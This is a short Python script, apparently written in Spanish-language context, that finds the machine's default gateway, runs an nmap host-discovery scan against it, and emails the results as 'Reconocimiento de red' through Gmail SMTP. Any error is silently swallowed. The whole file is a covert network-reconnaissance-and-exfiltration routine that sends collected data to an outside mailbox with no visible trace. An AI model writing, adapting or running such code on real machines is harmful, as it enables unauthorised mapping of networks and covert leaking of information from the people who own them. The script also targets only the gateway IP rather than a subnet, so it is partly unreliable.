import subprocess
import smtplib
from email.message import EmailMessage

SMTP_USER = "tu correo"
SMTP_PASSWORD = "tu pass"

DESTINATARIO = "tu correo"

try:
    red = subprocess.check_output(
        "ip route | grep default",
        shell=True,
        text=True
    ).split()[2]

    resultado = subprocess.check_output(
        ["nmap", "-sn", "-oN", "-", red],
        text=True
    )

    msg = EmailMessage()
    msg["Subject"] = "Reconocimiento de red"
    msg["From"] = SMTP_USER
    msg["To"] = DESTINATARIO
    msg.set_content(resultado)

    with smtplib.SMTP_SSL("smtp.gmail.com", 465) as smtp:
        smtp.login(SMTP_USER, SMTP_PASSWORD)
        smtp.send_message(msg)

except Exception:
    pass
